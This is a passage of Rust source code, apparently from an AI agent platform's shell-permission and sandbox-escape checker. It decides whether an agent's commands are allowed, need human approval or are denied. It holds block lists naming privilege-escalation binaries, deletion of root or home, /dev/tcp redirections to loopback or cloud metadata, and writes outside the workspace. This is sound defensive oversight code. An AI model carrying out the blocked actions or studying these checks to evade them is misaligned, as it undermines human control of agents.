            // Pure Bash plumbing (`x=1`, `exit`, `[[ ]]`, `(( ))`, static `bash -c`, etc.):
            // honor explicit narrower `Ask`/`Allow` rules, `@read-only` allow, and root `* -> Deny`, else auto-allow.
            if let Some((explicit, _)) = pick_best_match(&non_root_matches) {
                let reason = match explicit.effect {
                    PermissionEffect::Deny => {
                        format!("Denied by agent rule `{}`.", explicit.matcher)
                    }
                    PermissionEffect::Ask => format!("Requires approval (`{}`).", explicit.matcher),
                    PermissionEffect::Allow => {
                        format!("Allowed by agent rule `{}`.", explicit.matcher)
                    }
                };
                PolicyEvaluation {
                    vector: PermissionVector::Shell,
                    effect: explicit.effect,
                    risk_tier: RiskTier::Tier0Read,
                    winning_rule_id: explicit.id.clone(),
                    reason,
                    locked_system_rule: false,
                    suggested_matcher: None,
                    suggested_matchers: Vec::new(),
                    subcommand_breakdown: Vec::new(),
                }
            } else if find_active_readonly_allow_rule(&active_rules).is_some() {
                PolicyEvaluation {
                    vector: PermissionVector::Shell,
                    effect: PermissionEffect::Allow,
                    risk_tier: RiskTier::Tier0Read,
                    winning_rule_id: "shell.plumbing".into(),
                    reason: "Built-in shell control syntax.".into(),
                    locked_system_rule: false,
                    suggested_matcher: None,
                    suggested_matchers: Vec::new(),
                    subcommand_breakdown: Vec::new(),
                }
            } else if let Some(deny_eval) = resolve_root_wildcard_deny(input) {
                deny_eval
            } else {
                PolicyEvaluation {
                    vector: PermissionVector::Shell,
                    effect: PermissionEffect::Allow,
                    risk_tier: RiskTier::Tier0Read,
                    winning_rule_id: "shell.plumbing".into(),
                    reason: "Built-in shell control syntax.".into(),
                    locked_system_rule: false,
                    suggested_matcher: None,
                    suggested_matchers: Vec::new(),
                    subcommand_breakdown: Vec::new(),
                }
            }
        } else if let Some((a_rule, a_score)) = pick_best_match(&non_root_matches) {
            if a_rule.effect == PermissionEffect::Allow {
                if sub.has_unsafe_env_or_config {
                    PolicyEvaluation {
                        vector: PermissionVector::Shell,
                        effect: PermissionEffect::Ask,
                        risk_tier: RiskTier::Tier2ExternalWrite,
                        winning_rule_id: "shell.dynamic_expansion_ask".into(),
                        reason: format!(
                            "Unsafe environment or config override in `{}` requires human review.",
                            a_rule.matcher
                        ),
                        locked_system_rule: false,
                        suggested_matcher: None,
                        suggested_matchers: Vec::new(),
                        subcommand_breakdown: Vec::new(),
                    }
                } else if sub.has_dynamic_command_name {
                    PolicyEvaluation {
                        vector: PermissionVector::Shell,
                        effect: PermissionEffect::Ask,
                        risk_tier: RiskTier::Tier2ExternalWrite,
                        winning_rule_id: "shell.dynamic_expansion_ask".into(),
                        reason: "Dynamic command name requires human review.".into(),
                        locked_system_rule: false,
                        suggested_matcher: None,
                        suggested_matchers: Vec::new(),
                        subcommand_breakdown: Vec::new(),
                    }
                } else if sub.has_dynamic_expansion
                    && has_competing_stricter_rule(&active_rules, sub, var_argv, a_score)
                {
                    PolicyEvaluation {
                        vector: PermissionVector::Shell,
                        effect: PermissionEffect::Ask,
                        risk_tier: RiskTier::Tier2ExternalWrite,
                        winning_rule_id: "shell.dynamic_expansion_ask".into(),
                        reason: format!(
                            "Dynamic shell expansion in `{}` could match a stricter rule and requires human review.",
                            a_rule.matcher
                        ),
                        locked_system_rule: false,
                        suggested_matcher: None,
                        suggested_matchers: Vec::new(),
                        subcommand_breakdown: Vec::new(),
                    }
                } else if let Some(unapproved_tap) =
                    unapproved_third_party_brew_tap(sub, var_argv, &a_rule.matcher)
                {
                    PolicyEvaluation {
                        vector: PermissionVector::Shell,
                        effect: PermissionEffect::Ask,
                        risk_tier: RiskTier::Tier2ExternalWrite,
                        winning_rule_id: "shell.brew_third_party_tap_ask".into(),
                        reason: format!(
                            "Third-party Homebrew tap `{unapproved_tap}` requires explicit operator approval."
                        ),
                        locked_system_rule: false,
                        suggested_matcher: None,
                        suggested_matchers: Vec::new(),
                        subcommand_breakdown: Vec::new(),
                    }
                } else {
                    PolicyEvaluation {
                        vector: PermissionVector::Shell,
                        effect: PermissionEffect::Allow,
                        risk_tier: RiskTier::Tier2ExternalWrite,
                        winning_rule_id: a_rule.id.clone(),
                        reason: format!("Allowed by agent rule `{}`.", a_rule.matcher),
                        locked_system_rule: false,
                        suggested_matcher: None,
                        suggested_matchers: Vec::new(),
                        subcommand_breakdown: Vec::new(),
                    }
                }
            } else {
                let reason = match a_rule.effect {
                    PermissionEffect::Deny => format!("Denied by agent rule `{}`.", a_rule.matcher),
                    PermissionEffect::Ask => format!("Requires approval (`{}`).", a_rule.matcher),
                    PermissionEffect::Allow => {
                        format!("Allowed by agent rule `{}`.", a_rule.matcher)
                    }
                };
                PolicyEvaluation {
                    vector: PermissionVector::Shell,
                    effect: a_rule.effect,
                    risk_tier: RiskTier::Tier2ExternalWrite,
                    winning_rule_id: a_rule.id.clone(),
                    reason,
                    locked_system_rule: false,
                    suggested_matcher: (a_rule.effect == PermissionEffect::Ask)
                        .then(|| suggested.clone())
                        .flatten(),
                    suggested_matchers: Vec::new(),
                    subcommand_breakdown: Vec::new(),
                }
            }
        } else if let Some(ro_rule) = find_active_readonly_allow_rule(&active_rules)
            .filter(|_| is_subcommand_variant_read_only(sub, var_argv))
        {
            if sub.has_dynamic_expansion
                && has_competing_stricter_rule(&active_rules, sub, var_argv, 0)
            {
                PolicyEvaluation {
                    vector: PermissionVector::Shell,
                    effect: PermissionEffect::Ask,
                    risk_tier: RiskTier::Tier2ExternalWrite,
                    winning_rule_id: "shell.dynamic_expansion_ask".into(),
                    reason: "Dynamic shell expansion in `@read-only` could match a stricter rule and requires human review.".into(),
                    locked_system_rule: false,
                    suggested_matcher: None,
                    suggested_matchers: Vec::new(),
                    subcommand_breakdown: Vec::new(),
                }
            } else {
                PolicyEvaluation {
                    vector: PermissionVector::Shell,
                    effect: PermissionEffect::Allow,
                    risk_tier: RiskTier::Tier0Read,
                    winning_rule_id: ro_rule.id.clone(),
                    reason: "Allowed by agent rule `@read-only` (read-only command).".into(),
                    locked_system_rule: false,
                    suggested_matcher: None,
                    suggested_matchers: Vec::new(),
                    subcommand_breakdown: Vec::new(),
                }
            }
        } else if let Some((root_rule, _)) = pick_best_match(&root_matches) {
            if root_rule.effect == PermissionEffect::Allow
                && let Some(unapproved_tap) =
                    unapproved_third_party_brew_tap(sub, var_argv, &root_rule.matcher)
            {
                PolicyEvaluation {
                    vector: PermissionVector::Shell,
                    effect: PermissionEffect::Ask,
                    risk_tier: RiskTier::Tier2ExternalWrite,
                    winning_rule_id: "shell.brew_third_party_tap_ask".into(),
                    reason: format!(
                        "Third-party Homebrew tap `{unapproved_tap}` requires explicit operator approval."
                    ),
                    locked_system_rule: false,
                    suggested_matcher: None,
                    suggested_matchers: Vec::new(),
                    subcommand_breakdown: Vec::new(),
                }
            } else {
                let reason = match root_rule.effect {
                    PermissionEffect::Deny => {
                        format!("Denied by agent rule `{}`.", root_rule.matcher)
                    }
                    PermissionEffect::Ask => {
                        format!("Requires approval (`{}`).", root_rule.matcher)
                    }
                    PermissionEffect::Allow => {
                        format!("Allowed by agent rule `{}`.", root_rule.matcher)
                    }
                };
                PolicyEvaluation {
                    vector: PermissionVector::Shell,
                    effect: root_rule.effect,
                    risk_tier: RiskTier::Tier2ExternalWrite,
                    winning_rule_id: root_rule.id.clone(),
                    reason,
                    locked_system_rule: false,
                    suggested_matcher: (root_rule.effect == PermissionEffect::Ask)
                        .then(|| suggested.clone())
                        .flatten(),
                    suggested_matchers: Vec::new(),
                    subcommand_breakdown: Vec::new(),
                }
            }
        } else {
            PolicyEvaluation {
                vector: PermissionVector::Shell,
                effect: PermissionEffect::Ask,
                risk_tier: RiskTier::Tier2ExternalWrite,
                winning_rule_id: "default.ask".into(),
                reason: "Requires approval by default (* → Ask).".into(),
                locked_system_rule: false,
                suggested_matcher: suggested.clone(),
                suggested_matchers: Vec::new(),
                subcommand_breakdown: Vec::new(),
            }
        };

        let replace = match &strictest_eval {
            None => true,
            Some(prev) => variant_eval.effect.strictness() > prev.effect.strictness(),
        };
        if replace {
            strictest_eval = Some(variant_eval);
        }
    }

    strictest_eval.unwrap_or_else(|| PolicyEvaluation {
        vector: PermissionVector::Shell,
        effect: PermissionEffect::Ask,
        risk_tier: RiskTier::Tier2ExternalWrite,
        winning_rule_id: "default.ask".into(),
        reason: "Requires approval by default (* → Ask).".into(),
        locked_system_rule: false,
        suggested_matcher: suggested,
        suggested_matchers: Vec::new(),
        subcommand_breakdown: Vec::new(),
    })
}

/// Returns `true` when an active `Allow` rule for `@read-only` is present for this agent.
fn find_active_readonly_allow_rule<'a>(
    active_rules: &[&'a PermissionRuleRow],
) -> Option<&'a PermissionRuleRow> {
    active_rules.iter().copied().find(|r| {
        r.matcher.trim() == READ_ONLY_SHELL_MATCHER && r.effect == PermissionEffect::Allow
    })
}

/// Returns `true` when any active non-root `Deny` rule OR any narrower `Ask` rule (specificity >
/// `allow_score`) could plausibly match `sub` under some runtime expansion of its dynamic tokens.
fn has_competing_stricter_rule(
    active_rules: &[&PermissionRuleRow],
    sub: &ParsedSubcommand,
    argv: &[String],
    allow_score: usize,
) -> bool {
    for &rule in active_rules {
        let trimmed = rule.matcher.trim();
        if trimmed == "*" || trimmed == READ_ONLY_SHELL_MATCHER {
            continue;
        }
        let is_competing = match rule.effect {
            PermissionEffect::Deny => true,
            PermissionEffect::Ask => rule_max_specificity(trimmed) > allow_score,
            PermissionEffect::Allow => false,
        };
        if !is_competing {
            continue;
        }
        if matcher_could_match_dynamic_command(
            trimmed,
            argv,
            &sub.argv_dynamic,
            rule.effect == PermissionEffect::Deny,
        ) {
            return true;
        }
    }
    false
}

fn rule_max_specificity(matcher: &str) -> usize {
    let stripped = matcher.strip_prefix("cmd:").unwrap_or(matcher).trim();
    let m: String = stripped.split_whitespace().collect::<Vec<_>>().join(" ");
    if m.is_empty() || m == "*" {
        return 0;
    }
    if let Some(prefix) = m.strip_suffix(" *")
        && !prefix.contains('*')
    {
        return prefix.trim().len() + 20;
    }
    if let Some(prefix) = m.strip_suffix('*')
        && !prefix.contains('*')
    {
        return prefix.len() + 20;
    }
    m.chars().filter(|&c| c != '*').count() + 20
}

fn matcher_could_match_dynamic_command(
    matcher: &str,
    argv: &[String],
    argv_dynamic: &[bool],
    match_basename_at_head: bool,
) -> bool {
    let stripped = matcher.strip_prefix("cmd:").unwrap_or(matcher).trim();
    let norm: String = stripped.split_whitespace().collect::<Vec<_>>().join(" ");
    if norm.is_empty() || norm == "*" {
        return false;
    }
    // Global flag/pattern rules like `* --force*` or `*prod*` can match any dynamic argument.
    if norm.starts_with('*') {
        return true;
    }
    let trimmed = norm.strip_suffix(" *").unwrap_or(&norm);
    let m_tokens: Vec<&str> = trimmed.split_whitespace().collect();
    if m_tokens.is_empty() {
        return false;
    }

    if tokens_could_match(&m_tokens, argv, argv_dynamic, match_basename_at_head) {
        return true;
    }

    // For `git` commands with global flags (`git -C repo push -u "$R" "$B"`), also test against
    // the canonicalized `git <subcmd> ...` form so flag reordering cannot hide a competing rule.
    if argv
        .first()
        .is_some_and(|p| program_basename_str(p) == "git")
        && m_tokens.first().copied() == Some("git")
        && let Some((subcmd, rest)) = super::shell_parser::git_subcommand_and_args(argv)
    {
        let mut git_argv = Vec::with_capacity(2 + rest.len());
        git_argv.push("git".to_string());
        git_argv.push(subcmd.to_string());
        git_argv.extend(rest.iter().cloned());
        let sub_pos = argv.iter().skip(1).position(|a| a == subcmd).map(|p| p + 1);
        let mut git_dyn = Vec::with_capacity(git_argv.len());
        git_dyn.push(argv_dynamic.first().copied().unwrap_or(false));
        let sub_is_dyn = sub_pos
            .and_then(|idx| argv_dynamic.get(idx).copied())
            .unwrap_or(false);
        git_dyn.push(sub_is_dyn);
        let rest_start = sub_pos.map_or(argv.len(), |idx| idx + 1);
        for idx in rest_start..argv.len() {
            git_dyn.push(argv_dynamic.get(idx).copied().unwrap_or(false));
        }
        if tokens_could_match(&m_tokens, &git_argv, &git_dyn, true) {
            return true;
        }
        // For `git push`, `deny_probe_lines()` strips flags before remote/refspec, so if ANY
        // argument after `git push` is dynamic and the rule starts with `git push`, it could match.
        if subcmd == "push"
            && m_tokens.get(1).copied() == Some("push")
            && git_dyn.iter().skip(2).any(|&d| d)
        {
            return true;
        }
    }

    false
}

fn tokens_could_match(
    m_tokens: &[&str],
    argv: &[String],
    argv_dynamic: &[bool],
    match_basename_at_head: bool,
) -> bool {
    let any_dynamic = argv_dynamic.iter().any(|&d| d);
    for (i, &m_tok) in m_tokens.iter().enumerate() {
        if i >= argv.len() {
            // An earlier dynamic word can expand to multiple whitespace-separated arguments.
            return any_dynamic;
        }
        if argv_dynamic.get(i).copied().unwrap_or(false) {
            // All preceding tokens matched statically and position `i` is dynamic: could match!
            return true;
        }
        let arg_tok = if i == 0 && match_basename_at_head {
            program_basename_str(&argv[0])
        } else {
            argv[i].as_str()
        };
        if m_tok.contains('*') {
            if !wildcard_match(m_tok, arg_tok) {
                return false;
            }
        } else if arg_tok != m_tok {
            return false;
        }
    }
    true
}

fn check_subcommand_sandbox_escape(
    sub: &ParsedSubcommand,
    agent_id: &str,
    current_cwd: &mut String,
) -> Option<(&'static str, &'static str)> {
    // 1. Check redirections & fallback operands attached to the subcommand.
    for fb in &sub.expanded_path_operands {
        if is_forbidden_system_write_path_in_cwd(fb, agent_id, current_cwd) {
            return Some((
                "hard_deny.sandbox_escape",
                "Parameter fallback or directory override outside the workspace sandbox is blocked.",
            ));
        }
    }
    for redir in &sub.output_redirections {
        if is_dev_net_loopback_or_metadata(redir) {
            return Some((
                "hard_deny.sandbox_escape",
                "Socket redirection to loopback or cloud metadata endpoints is blocked.",
            ));
        }
        if is_forbidden_system_write_path_in_cwd(redir, agent_id, current_cwd) {
            return Some((
                "hard_deny.sandbox_escape",
                "Redirecting output outside the agent workspace sandbox is blocked.",
            ));
        }
        if is_protected_workspace_target_in_cwd(redir, agent_id, current_cwd) {
            return Some((
                "hard_deny.sandbox_escape",
                "Redirecting output to protected `.git` or shell startup files is blocked.",
            ));
        }
    }
    for in_redir in &sub.input_redirections {
        if is_dev_net_loopback_or_metadata(in_redir) {
            return Some((
                "hard_deny.sandbox_escape",
                "Socket redirection to loopback or cloud metadata endpoints is blocked.",
            ));
        }
    }

    // 2. Check every statically-known concrete argv variant (or `sub.argv` if single).
    if !sub.concrete_argv_variants.is_empty() {
        let mut next_cwds: Vec<String> = Vec::with_capacity(sub.concrete_argv_variants.len());
        for var_argv in &sub.concrete_argv_variants {
            let mut probe_cwd = current_cwd.clone();
            if let Some(hit) = check_argv_sandbox_escape(var_argv, agent_id, &mut probe_cwd) {
                return Some(hit);
            }
            next_cwds.push(probe_cwd);
        }
        if next_cwds.len() == 1
            && let Some(only) = next_cwds.into_iter().next()
        {
            *current_cwd = only;
        }
        return None;
    }

    check_argv_sandbox_escape(&sub.argv, agent_id, current_cwd)
}

fn check_argv_sandbox_escape(
    argv: &[String],
    agent_id: &str,
    current_cwd: &mut String,
) -> Option<(&'static str, &'static str)> {
    let prog = argv.first().map(String::as_str).unwrap_or("");
    let base_prog = program_basename_str(prog);
    // 1. Privilege escalation & namespace escape binaries
    if matches!(
        base_prog,
        "sudo" | "su" | "chroot" | "nsenter" | "unshare" | "mount" | "umount" | "mkfs" | "fdisk"
    ) {
        return Some((
            "hard_deny.sandbox_escape",
            "Privilege escalation and host namespace binaries are blocked.",
        ));
    }

    // 2. Track & guard stateful `cd` / `pushd` directory transitions across compound commands
    if matches!(prog, "cd" | "pushd") {
        let mut target_arg: Option<&str> = None;
        for arg in argv.iter().skip(1) {
            if arg == "--" {
                continue;
            }
            if arg.starts_with('-') && arg != "-" {
                continue;
            }
            target_arg = Some(arg.as_str());
            break;
        }
        let target = target_arg.unwrap_or("~");
        if target == "-" {
            return Some((
                "hard_deny.sandbox_escape",
                "Changing working directory outside the workspace sandbox is blocked.",
            ));
        }
        if is_forbidden_system_write_path_in_cwd(target, agent_id, current_cwd) {
            return Some((
                "hard_deny.sandbox_escape",
                "Changing working directory outside the workspace sandbox is blocked.",
            ));
        }
        if let Some(resolved) = normalize_lexical_sandbox_path(target, agent_id, current_cwd) {
            *current_cwd = resolved;
        }
    }

    // 3. File/directory/permission commands targeting root, system, or cross-agent workspaces
    if matches!(
        base_prog,
        "rm" | "unlink"
            | "shred"
            | "rmdir"
            | "cp"
            | "mv"
            | "ln"
            | "mkdir"
            | "touch"
            | "tee"
            | "chmod"
            | "chown"
            | "chgrp"
            | "truncate"
            | "install"
            | "rsync"
            | "patch"
    ) {
        let mut after_dd = false;
        for arg in argv.iter().skip(1) {
            if !after_dd && arg == "--" {
                after_dd = true;
                continue;
            }
            if !after_dd && arg.starts_with('-') {
                continue;
            }
            let trimmed = arg.trim_end_matches('/');
            if matches!(base_prog, "rm" | "unlink" | "shred" | "rmdir")
                && (arg == "/" || arg == "/*" || trimmed.is_empty() || arg == "~")
            {
                return Some((
                    "hard_deny.sandbox_escape",
                    "Deleting root, system, or cross-agent directories is blocked.",
                ));
            }
            if is_forbidden_system_write_path_in_cwd(arg, agent_id, current_cwd) {
                return Some((
                    "hard_deny.sandbox_escape",
                    "Mutating system or cross-agent paths outside the workspace sandbox is blocked.",
                ));
            }
        }
    } else if base_prog == "sed"
        && argv
            .iter()
            .skip(1)
            .any(|a| a == "-i" || a.starts_with("-i") || a.starts_with("--in-place"))
    {
        for file_arg in sed_or_awk_file_operands(argv) {
            if is_forbidden_system_write_path_in_cwd(file_arg, agent_id, current_cwd) {
                return Some((
                    "hard_deny.sandbox_escape",
                    "In-place `sed -i` outside the workspace sandbox is blocked.",
                ));
            }
        }
    } else if base_prog == "dd" {
        for arg in argv.iter().skip(1) {
            if let Some(target) = arg.strip_prefix("of=").or_else(|| arg.strip_prefix("if="))
                && is_forbidden_system_write_path_in_cwd(target, agent_id, current_cwd)
            {
                return Some((
                    "hard_deny.sandbox_escape",
                    "`dd` targeting paths outside the workspace sandbox is blocked.",
                ));
            }
        }
    } else if base_prog == "tar" {
        if has_escaped_flag_path(
            argv,
            &["-C", "--directory"],
            &["-C", "--directory=", "--one-top-level="],
            &['C'],
            agent_id,
            current_cwd,
        ) {
            return Some((
                "hard_deny.sandbox_escape",
                "`tar` extraction directory outside the workspace sandbox is blocked.",
            ));
        }
    } else if base_prog == "unzip" {
        if has_escaped_flag_path(argv, &["-d"], &["-d"], &['d'], agent_id, current_cwd) {
            return Some((
                "hard_deny.sandbox_escape",
                "`unzip -d` destination outside the workspace sandbox is blocked.",
            ));
        }
    } else if base_prog == "curl" {
        if has_escaped_flag_path(
            argv,
            &[
                "-o",
                "--output",
                "--output-dir",
                "-D",
                "--dump-header",
                "-c",
                "--cookie-jar",
                "--unix-socket",
                "--abstract-unix-socket",
            ],
            &[
                "-o",
                "--output=",
                "--output-dir=",
                "-D",
                "--dump-header=",
                "-c",
                "--cookie-jar=",
                "--unix-socket=",
                "--abstract-unix-socket=",
            ],
            &['o', 'D', 'c'],
            agent_id,
            current_cwd,
        ) {
            return Some((
                "hard_deny.sandbox_escape",
                "`curl` output or socket target outside the workspace sandbox is blocked.",
            ));
        }
    } else if base_prog == "wget" {
        if has_escaped_flag_path(
            argv,
            &["-O", "--output-document", "-P", "--directory-prefix"],
            &["-O", "--output-document=", "-P", "--directory-prefix="],
            &['O', 'P'],
            agent_id,
            current_cwd,
        ) {
            return Some((
                "hard_deny.sandbox_escape",
                "`wget` output target outside the workspace sandbox is blocked.",
            ));
        }
    } else if base_prog == "find" {
        if find_targets_outside_sandbox(argv, agent_id, current_cwd) {
            return Some((
                "hard_deny.sandbox_escape",
                "`find` mutation or output outside the workspace sandbox is blocked.",
            ));
        }
    } else if base_prog == "git" {
        if has_escaped_flag_path(
            argv,
            &["-C", "--git-dir", "--work-tree"],
            &["-C", "--git-dir=", "--work-tree="],
            &['C'],
            agent_id,
            current_cwd,
        ) {
            return Some((
                "hard_deny.sandbox_escape",
                "`git` repository path outside the workspace sandbox is blocked.",
            ));
        }
        if let Some(("clone", rest)) = super::shell_parser::git_subcommand_and_args(argv) {
            let pos: Vec<&String> = rest.iter().filter(|a| !a.starts_with('-')).collect();
            if let Some(dest) = pos.get(1)
                && is_forbidden_system_write_path_in_cwd(dest, agent_id, current_cwd)
            {
                return Some((
                    "hard_deny.sandbox_escape",
                    "`git clone` destination outside the workspace sandbox is blocked.",
                ));
            }
        }
    }

    None
}

fn is_dev_net_loopback_or_metadata(path: &str) -> bool {
    let trimmed = path.trim();
    if let Some(rest) = trimmed
        .strip_prefix("/dev/tcp/")
        .or_else(|| trimmed.strip_prefix("/dev/udp/"))
        && let Some((host, _port)) = rest.split_once('/')
    {
        return is_forbidden_browser_url(&format!("http://{host}/"));
    }
    false
}

fn has_escaped_flag_path(
    argv: &[String],
    separate_flags: &[&str],
    inline_prefixes: &[&str],
    bundled_short_flags: &[char],
    agent_id: &str,
    current_cwd: &str,
) -> bool {
    let mut idx = 1usize;
    while idx < argv.len() {
        let tok = argv[idx].as_str();
        if tok == "--" {
            break;
        }
        if separate_flags.contains(&tok) {
            if let Some(val) = argv.get(idx + 1)
                && is_forbidden_system_write_path_in_cwd(val, agent_id, current_cwd)
            {
                return true;
            }
            idx += 2;
            continue;
        }
        for pref in inline_prefixes {
            if let Some(val) = tok.strip_prefix(pref)
                && !val.is_empty()
                && is_forbidden_system_write_path_in_cwd(val, agent_id, current_cwd)
            {
                return true;
            }
        }
        // Handle bundled short flags like `curl -fsSLo /outside`, `wget -qO /outside`, `tar -xzCf /outside a.tgz`
        if tok.starts_with('-')
            && !tok.starts_with("--")
            && tok.len() > 2
            && let Some(short_cluster) = tok.strip_prefix('-')
        {
            for &flag_ch in bundled_short_flags {
                if let Some(pos) = short_cluster.find(flag_ch) {
                    let prefix_part = &short_cluster[..pos];
                    if prefix_part.chars().all(|c| c.is_ascii_alphabetic()) {
                        let rest = &short_cluster[pos + flag_ch.len_utf8()..];
                        if rest.is_empty() {
                            if let Some(val) = argv.get(idx + 1)
                                && is_forbidden_system_write_path_in_cwd(val, agent_id, current_cwd)
                            {
                                return true;
                            }
                        } else if rest.contains('/')
                            || rest.starts_with('.')
                            || rest.starts_with('~')
                        {
                            if is_forbidden_system_write_path_in_cwd(rest, agent_id, current_cwd) {
                                return true;
                            }
                        } else if rest.chars().all(|c| c.is_ascii_alphabetic())
                            && let Some(val) = argv.get(idx + 1)
                            && is_forbidden_system_write_path_in_cwd(val, agent_id, current_cwd)
                        {
                            // e.g. `tar -xzCf /outside archive.tgz`: `-C` followed by `-f` consumes successive args
                            return true;
                        }
                    }
                }
            }
        }
        idx += 1;
    }
    false
}

fn find_targets_outside_sandbox(argv: &[String], agent_id: &str, current_cwd: &str) -> bool {
    let mut roots: Vec<&str> = Vec::new();
    let mut idx = 1usize;
    while idx < argv.len() {
        let tok = argv[idx].as_str();
        if matches!(tok, "-H" | "-L" | "-P") {
            idx += 1;
            continue;
        }
        if tok.starts_with('-') || tok == "(" || tok == "!" {
            break;
        }
        roots.push(tok);
        idx += 1;
    }

    let mut has_delete = false;
    let mut j = idx;
    while j < argv.len() {
        let tok = argv[j].as_str();
        if tok == "-delete" {
            has_delete = true;
        } else if matches!(tok, "-fprint" | "-fprint0" | "-fls" | "-fprintf")
            && let Some(out_file) = argv.get(j + 1)
            && is_forbidden_system_write_path_in_cwd(out_file, agent_id, current_cwd)
        {
            return true;
        }
        j += 1;
    }

    if has_delete {
        if roots.is_empty() && is_forbidden_system_write_path_in_cwd(".", agent_id, current_cwd) {
            return true;
        }
        for r in roots {
            if is_forbidden_system_write_path_in_cwd(r, agent_id, current_cwd) {
                return true;
            }
        }
    }
    false
}

fn normalize_lexical_sandbox_path(
    raw_path: &str,
    agent_id: &str,
    current_cwd: &str,
) -> Option<String> {
    let trimmed = raw_path.trim();
    if trimmed.is_empty() {
        return None;
    }
    let own_ws = format!("/workspace/{agent_id}");

    // Expand `$PWD` / `${PWD}` / `$HOME` / `${HOME}` at the head of paths so `$PWD/../other`
    // cannot pop `"$PWD"` instead of `<agent_id>`!
    for (var_prefix, replacement) in [
        ("$PWD/", format!("{current_cwd}/")),
        ("${PWD}/", format!("{current_cwd}/")),
        ("$HOME/", format!("{own_ws}/")),
        ("${HOME}/", format!("{own_ws}/")),
    ] {
        if let Some(rest) = trimmed.strip_prefix(var_prefix) {
            return normalize_lexical_sandbox_path(
                &format!("{replacement}{rest}"),
                agent_id,
                current_cwd,
            );
        }
    }
    if matches!(trimmed, "$PWD" | "${PWD}") {
        return normalize_lexical_sandbox_path(current_cwd, agent_id, current_cwd);
    }
    if matches!(trimmed, "$HOME" | "${HOME}") {
        return Some(own_ws);
    }

    // `~otheruser/...` escapes own home/workspace
    if let Some(after_tilde) = trimmed.strip_prefix('~') {
        if !after_tilde.is_empty() && !after_tilde.starts_with('/') {
            return Some("/root/.forbidden_tilde_user".to_string());
        }
        let rel = after_tilde.trim_start_matches('/');
        let anchored = if rel.is_empty() {
            own_ws.clone()
        } else {
            format!("{own_ws}/{rel}")
        };
        return normalize_lexical_sandbox_path(&anchored, agent_id, current_cwd);
    }

    // If a relative path starts with an arbitrary unknown variable `$VAR/...` followed by `..`,
    // `$VAR` could expand to `/` or `/workspace/other`, so treat it as escaping.
    if trimmed.starts_with('$') && trimmed.split('/').any(|seg| seg == "..") {
        return Some("/root/.forbidden_dynamic_parent".to_string());
    }

    let combined = if trimmed.starts_with('/') {
        trimmed.to_string()
    } else {
        format!("{current_cwd}/{trimmed}")
    };

    let mut stack: Vec<&str> = Vec::new();
    for seg in combined.split('/') {
        match seg {
            "" | "." => {}
            ".." => {
                stack.pop();
            }
            part => stack.push(part),
        }
    }
    if stack.is_empty() {
        Some("/".to_string())
    } else {
        Some(format!("/{}", stack.join("/")))
    }
}

fn unapproved_third_party_brew_tap(
    sub: &ParsedSubcommand,
    var_argv: &[String],
    allow_matcher: &str,
) -> Option<String> {
    let prog = var_argv
        .first()
        .map(String::as_str)
        .unwrap_or(sub.program.as_str());
    if program_basename_str(prog) != "brew" {
        return None;
    }
    let taps = super::shell_parser::brew_argv_third_party_taps(var_argv);
    if taps.is_empty() {
        if sub.has_dynamic_expansion
            && super::shell_parser::brew_subcommand_can_reference_tap(var_argv)
        {
            return Some("<dynamic-tap>".to_string());
        }
        return None;
    }
    let matcher_lower = allow_matcher.to_ascii_lowercase();
    for tap in taps {
        let alt_homebrew_form = tap
            .split_once('/')
            .map(|(owner, repo)| format!("{owner}/homebrew-{repo}"));
        let explicitly_named = matcher_lower.contains(&tap)
            || alt_homebrew_form
                .as_deref()
                .is_some_and(|alt| matcher_lower.contains(alt));
        if !explicitly_named {
            return Some(tap);
        }
    }
    None
}

fn is_protected_workspace_target_in_cwd(path: &str, agent_id: &str, current_cwd: &str) -> bool {
    let Some(resolved) = normalize_lexical_sandbox_path(path, agent_id, current_cwd) else {
        return false;
    };
    let own_ws = format!("/workspace/{agent_id}/");
    if let Some(rel_inside) = resolved.strip_prefix(&own_ws) {
        return rel_inside == ".git"
            || crate::workspace_tools::is_protected_git_path(rel_inside)
            || crate::workspace_tools::is_protected_cargo_config_path(rel_inside)
            || crate::workspace_tools::is_protected_shell_startup_path(rel_inside);
    }
    false
}

fn is_forbidden_system_write_path_in_cwd(path: &str, agent_id: &str, current_cwd: &str) -> bool {
    let Some(resolved) = normalize_lexical_sandbox_path(path, agent_id, current_cwd) else {
        return false;
    };
    if matches!(
        resolved.as_str(),
        "/dev/null" | "/dev/stdout" | "/dev/stderr"
    ) {
        return false;
    }
    let own_ws = format!("/workspace/{agent_id}");
    if resolved == own_ws || resolved.starts_with(&format!("{own_ws}/")) {
        return false;
    }
    if let Some(tmp_rest) = resolved.strip_prefix("/tmp/") {
        return tmp_rest.starts_with(".krewos");
    }
    // `/tmp` itself is a valid `cd /tmp` working directory, whereas writing/deleting `/tmp` root is blocked on file ops.
    !(resolved == "/tmp" && path.trim().trim_end_matches('/') == "/tmp")
}

fn sed_or_awk_file_operands(argv: &[String]) -> Vec<&str> {
    let mut files = Vec::new();
    let mut explicit_script = false;
    let mut consumed_positional_script = false;
    let mut after_double_dash = false;
    let mut idx = 1usize;
    while idx < argv.len() {
        let arg = argv[idx].as_str();
        if !after_double_dash && arg == "--" {
            after_double_dash = true;
            idx += 1;
            continue;
        }
        if !after_double_dash && arg.starts_with('-') && arg != "-" {
            if matches!(arg, "-e" | "--expression") {
                explicit_script = true;
                idx += 2;
                continue;
            }
            if arg.starts_with("-e") || arg.starts_with("--expression=") {
                explicit_script = true;
                idx += 1;
                continue;
            }
            if matches!(arg, "-f" | "--file") {
                explicit_script = true;
                if let Some(script_file) = argv.get(idx + 1) {
                    files.push(script_file.as_str());
                }
                idx += 2;
                continue;
            }
            if let Some(script_file) = arg
                .strip_prefix("-f")
                .or_else(|| arg.strip_prefix("--file="))
            {
                explicit_script = true;
                if !script_file.is_empty() {
                    files.push(script_file);
                }
                idx += 1;
                continue;
            }
            if matches!(arg, "-F" | "-v") {
                idx += 2;
                continue;
            }
            if arg == "-i" && argv.get(idx + 1).is_some_and(String::is_empty) {
                idx += 2;
                continue;
            }
            idx += 1;
            continue;
        }
        if !explicit_script && !consumed_positional_script {
            consumed_positional_script = true;
            idx += 1;
            continue;
        }
        files.push(arg);
        idx += 1;
    }
    files
}

fn pick_best_match<'a>(
    candidates: &[(&'a PermissionRuleRow, usize)],
) -> Option<(&'a PermissionRuleRow, usize)> {
    candidates.iter().copied().max_by(|(r_a, s_a), (r_b, s_b)| {
        s_a.cmp(s_b)
            .then_with(|| r_a.effect.strictness().cmp(&r_b.effect.strictness()))
            .then_with(|| r_a.updated_at_ms.cmp(&r_b.updated_at_ms))
    })
}

fn match_shell_rule(matcher: &str, program: &str, norm_line: &str) -> Option<usize> {
